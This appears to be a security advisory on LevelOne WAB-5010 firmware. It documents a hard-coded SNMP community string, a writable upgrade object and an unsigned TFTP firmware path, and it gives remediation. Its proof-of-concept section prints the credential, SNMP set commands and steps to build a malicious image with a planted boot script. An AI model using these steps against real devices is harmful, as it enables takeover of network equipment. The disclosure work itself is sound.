# LevelOne WAB-5010 — Hard-coded SNMP read/write community (a1sev5y7c39k) exposes vendor MIB read/write and unsigned TFTP firmware-upgrade routine (trigger chain partially confirmed)

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-798 (Use of Hard-coded Credentials); secondary CWE-306 (Missing Authentication for Critical Function), CWE-494 (Download of Code Without Integrity Check) |
| CVSS 3.1 | 5.4 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N` (confirmed unauthenticated LAN SNMP MIB read/write via hard-coded community; 7.5 `CVSS:3.1/AV:A/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H` conditional on resolving the second trigger OID and spoofing `AC_IP_ADDRESS`) |
| Affected firmware | `WAB-5010_MEYS.zip` — 4 SquashFS images (V2 / V2-S Build20200108, V3 / V3-S Build20200102); analysed image `WAB-5010-V2-Build20200108101353-EN.ubin` (`etc/lsb-version`: `LevelOne-WAB-5010-V2-Build20200108101353`, QSDK QCA9558.LN, Linux 3.3.8, MIPS32 BE, board `cus227`) |
| SHA-256 | ZIP `f2a8500bb05f75ace5a469c2b65d88e3ea2397d0a0e54c7d690296579026d28f`; analysed `.ubin` `9540a47e7ecf48a183b12f3c24cc665ab5d366704f73b3abe19b2ba50d836841` |
| Vendor | LevelOne |
| Firmware ID | B14-22 |
| Report date | 2026-12-28 |

## CVE Submission Summary
The LevelOne WAB-5010 firmware embeds a fixed SNMP read/write community string (`a1sev5y7c39k`) and wires a writable vendor MIB object into an unsigned TFTP firmware-upgrade path whose only integrity check is a self-reported MD5 digest and 2-byte hardware magic. Full-system emulation confirmed unauthenticated LAN SNMP read and write access using the hard-coded community, while the final OID that spawns the upgrade thread remains identified by static analysis only.
- **Affected Product & Firmware**: LevelOne WAB-5010 (`WAB-5010-V2-Build20200108101353-EN.ubin`; V2/V2-S Build20200108 and V3/V3-S Build20200102 in `WAB-5010_MEYS.zip`).
- **Vulnerability Type & CWE**: CWE-798 (Use of Hard-coded Credentials); secondary CWE-306 (Missing Authentication for Critical Function) and CWE-494 (Download of Code Without Integrity Check). CVSS 3.1: 5.4 (`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N`).
- **Vulnerable Component / Function**: `/sbin/snmpd` (hard-coded `rwcommunity` via `/bin/systemconf`, writable object `.1.3.6.1.4.1.33980.100.1.9.2.0`, upgrade thread `0x42b1cc`) and `/sbin/sysupgrade` / `platform_check_image`.
- **Attack Vector & Preconditions**: Adjacent/LAN network access to UDP 161 and knowledge of the compiled-in community; triggering the upgrade thread requires a second SNMP write (OID unresolved) and TFTP delivery from `AC_IP_ADDRESS` (default `192.168.188.1`, spoofable on LAN).
- **Confirmed Impact**: Unauthenticated read and modification of vendor MIB settings; conditionally, delivery and acceptance of attacker-built firmware lacking cryptographic signature verification.

## Summary
The SNMP agent of the LevelOne WAB-5010 access point is enabled at boot and configured with a single read/write community
string that is compiled into the firmware (`rwcommunity a1sev5y7c39k`); the same string is in `bin/systemconf` and `sbin/snmpd`.
Anyone on the LAN segment who sends this public string gets full read access to the vendor MIB and the right to write its
objects — no account, session or other credential is involved. Among the writable objects is the vendor "Upgrade sw" file
name, which feeds an agent routine that downloads the named file with TFTP and hands it to the firmware flash routine;
that routine never verifies a signature (the only check is an MD5 stored in the image itself plus a 2-byte magic).
Full-system QEMU verification confirmed that the vendor-started agent answers the hard-coded community, rejects `public` and `private`, and accepts unauthenticated writes to the "Upgrade sw" object.

## Vulnerability Details
All paths are inside the SquashFS of the `.ubin`; "offset" means file offset in the named binary (virtual address = offset + 0x400000).

1. **Where the community comes from** — `etc/rc.d/S65sysconfig` → `etc/init.d/sysconfig:15` runs `/bin/systemconf --init`.
   `bin/systemconf` (offsets 0x29568, 0x295a0, 0x2a944–0x2a9a0) writes `rwcommunity a1sev5y7c39k` / `rocommunity a1sev5y7c39k`
   into `/var/run/snmpd.conf`, copies `/sbin/snmpd` to `/var/snmpd`, starts it and guards it with `checkapp`. The agent itself
   regenerates the same file (offset 0xd7290 / 0xd72c8, code 0x42bc8c–0x42bdb8) whenever it receives an `++ACIP++…--ACIP--`
   datagram on UDP 7001. `etc/config/firewall` has `input ACCEPT` for the LAN zone and `agentAddress udp:161` binds all addresses.
   ![image](image/1.png)
2. **Writable "Upgrade sw" object** — the vendor MIB is registered in a UCD-style variable table (data 0xe50c0–0xe5300,
   handler 0x42c020, column jump table at 0x4d764c). Object `.1.3.6.1.4.1.33980.100.1.9.2.0` (OCTET STRING, writable) returns the
   write method 0x431e9c, which copies the SET value into the global buffer 0x5001fc (`memcpy`, code 0x431f8c–0x431fa8).
3. **What the agent does with it** — the upgrade thread (0x42b1cc, body 0x42b1e0–0x42b40c) calls `killallapp(1)`,
   `system("echo 1 >/proc/sys/vm/drop_caches")`, then `sprintf(cmd, "%s -r %s  %s", "tftp -g -l /var/downsw.bin", g_0x5001fc,
   inet_ntoa(g_0x500304))` and `do_system(cmd)`; `g_0x500304` is `AC_IP_ADDRESS` of `etc/config/systemconf/config/lan.conf`
   (default `192.168.188.1`). Afterwards it runs `do_system("(sleep 3; /var/upgrade-app downsw.bin )&")`.
   The thread is created by `pthread_create(…, 0x42b1cc, NULL)` at 0x42b6f8 ("Create upsw_thread"), reached from two write
   methods whose action branch tests the written value for 1: 0x434e7c (0x434f90–0x434fa8 → 0x42b654 → 0x42b11c) and 0x434ff0
   (0x435278–0x435290 → 0x42b688). I.e. a second SNMP write is the trigger. The agent itself does not verify the downloaded file.
   ![image](image/2.png)
4. **Executor and the only gate** — `/var/upgrade-app` is the copy of `usr/sbin/sysupgrade.sh` made by `usr/sbin/dev-init.sh:60`;
   line 29 runs `/sbin/sysupgrade <file>` (with `-n` when settings are reset). `sbin/sysupgrade:157-167` calls `platform_check_image`
   and, for board `cus227` (`lib/ar71xx.sh:223-224`), `lib/upgrade/platform.sh:254-267` compares (a) bytes 0..15 of the image
   (printed by `hexdump` as 32 hex digits) with the MD5 of everything behind byte 512 and (b) bytes 512..513 with the first two
   bytes of the flash `firmware` partition (`lib/ar71xx.sh:10-21`, read through `/dev/mtdblockN`). The first 16 bytes of the
   image hold the raw 16-byte MD5 digest (not 32 ASCII hex characters; the `hexdump` output is the 32-character hex rendering).
   Both values are chosen by whoever builds the image; no key, certificate or version check exists anywhere in the rootfs.
   Note also that OIDs `.1.3.6.1.4.1.33980.100.3.1.15`–`.25` are trap definitions and return `noSuchObject` on SNMP GET/SET;
   the writable "Upgrade sw" file-name object is `.100.1.9.2.0`.
5. **Flash write** — `platform_do_upgrade_cus227` (`lib/upgrade/cus227.sh:106-114`): `dd bs=512 skip=1 if=$file | mtd write - fw-2`,
   optional `mtd -e rootfs_data jffs2write …`, then `fw_setenv` swaps the U-Boot boot arguments to the second bank.
   ![image](image/3.png)

## Proof of Concept
Scripts are in `poc/` (stdlib-only SNMP client, image builder, VM harness).
1. Build an image in the vendor's update format — `poc/make_poc_image.py` writes `[16 raw MD5 bytes][496 zero bytes][payload]`;
   `poc/build_poc_images.sh <vendor .ubin> <dir>` produces `evil.bin` (vendor rootfs rebuilt with one added boot script
   `/pwned.sh` ← `/etc/rc.d/S99zz-pwned`, trailing bytes appended (note: on real flash, a rebuilt SquashFS must be padded/sized to preserve the fixed kernel uImage MTD partition offset); header MD5 `237cfd3e544db685af620cd3f4d47c71`
   equals `md5` of the payload, magic `6873`).
2. Serve the file with TFTP as `AC_IP_ADDRESS` (default 192.168.188.1) — on the default static LAN (192.168.188.253/24) this is
   any host that owns or spoofs that address.
3. `python3 poc/poc_snmp_upgrade.py -H <device> -p 161 -v 2c -c a1sev5y7c39k get 1.3.6.1.2.1.1.1.0` — answers without any credential.
4. `python3 poc/poc_snmp_upgrade.py -H <device> -c a1sev5y7c39k set 1.3.6.1.4.1.33980.100.1.9.2.0=s:evil.bin` — accepted (`noError`, verified).
5. Write the trigger object with the value 1 (write methods 0x434e7c / 0x434ff0) — **its OID remains unresolved** (see Emulation Verification);
   the agent then downloads the file and runs the flash routine, which accepts the image built in step 1.

## Impact
An adjacent, unauthenticated attacker with the firmware's public community string can read the whole vendor MIB and change its
settings. If the second SNMP trigger write and `AC_IP_ADDRESS` TFTP delivery are also satisfied (with a partition-aligned image),
the unsigned TFTP upgrade path could further allow firmware modification. Resetting the device does not help: the string is compiled in.

## Suggested Remediation
1. Remove the hard-coded community; require a per-device random community (or SNMPv3 with authentication) and make SNMP write
   access opt-in and LAN-firewalled.
2. Sign firmware images (e.g. an Ed25519/RSA signature over the payload verified by a public key in the bootloader) and refuse
   unsigned or older images in `platform_check_image` and in U-Boot.
3. Download firmware over an authenticated channel from a configured, verified AC and verify it in the agent before calling `upgrade-app`.

## Emulation Verification
Full-system QEMU (`qemu-system-mips -M malta -cpu 24Kf -m 256`, big-endian MIPS32) booted with the unmodified vendor
SquashFS tree as initramfs, running vendor `/etc/preinit`, `/sbin/init`, `rcS` and all daemons as shipped (`poc/emu/run_vm.sh`,
`vmd.py`, logs in `poc/emu/logs/`). Guest setup supplied board identifier `cus227` and standard mount/log paths required by the vendor scripts.
- `poc/emu/final_run.sh`: inside the guest `/var/run/snmpd.conf` contains `rwcommunity a1sev5y7c39k`; `/var/snmpd -p … -c /var/run/snmpd.conf`
  (started by `systemconf`) listens on `0.0.0.0:161`. From the network namespace: `public` and `private` → no answer (2 tries × 2 s);
  `a1sev5y7c39k` → `sysDescr "Linux WAB-5010 4.19.0-21-4kc-malta…"`, `sysObjectID 1.3.6.1.4.1.33980.100.1.1.1.1.10`, `sysName "WAB-5010"`
  (SNMPv2c and v1), vendor scalars: product `WAB-5010`, version `LevelOne-WAB-5010-V2-Build20200108101353`, web user name `admin`
  (`.100.1.1.1.1.62.1`). A GETNEXT walk enumerated 881 OIDs in the vendor tree.
- **Unauthenticated write**: `set 1.3.6.1.4.1.33980.100.1.9.2.0=s:evil.bin` → `error-status=0 (noError)`, value echoed.
  ![image](image/4_emulation.png)
- **Trigger-write probe results**: Setting the INTEGER objects `.100.1.1.1.1.{5,6,7,8,27,33,34,40,43,46,47,49,50,51,52,53,54,58,59,60}.1`
  to 1 returned `noError` without starting a download, while other OIDs returned `undoFailed`. One probe SET caused the guest to run the
  vendor upgrade scripts and reboot (`poc/emu/logs/console_final_boot.log`, lines 183–201); its specific OID was not isolated, so the
  thread-starting OID behind write methods `0x434e7c` / `0x434ff0` remains established by static disassembly only.
- **Download and image-check routines with vendor binaries**: A 183,299-byte test image (`mini2.bin`) using the vendor header format was
  fetched inside the guest via `tftp -g -l /var/downsw.bin -r mini2.bin 192.168.188.1` → `rc=0` with `md5sum` matching the host copy.
  Running `/var/upgrade-app downsw.bin` produced `Invalid image, hardware ID mismatch, hw: image:6873.` — confirming the MD5 gate **passed**
  and execution advanced to the flash-partition magic comparison. Invoking `platform_check_image` directly returned `rc=0` when the flash
  header read returned the expected `68 73` bytes, and `rc=1` (`Invalid image. Contents do not match checksum`) after flipping one payload byte.
  `platform_do_upgrade_cus227` on the downloaded file reached `mtd write - fw-2`.
  ![image](image/5_emulation.png)

## References
- Firmware URL: https://download.level1.info/Project/Firmware/WAB-5010_MEYS.zip
- Firmware ID: B14-22
- CWE-798: https://cwe.mitre.org/data/definitions/798.html · CWE-306: https://cwe.mitre.org/data/definitions/306.html · CWE-494: https://cwe.mitre.org/data/definitions/494.html
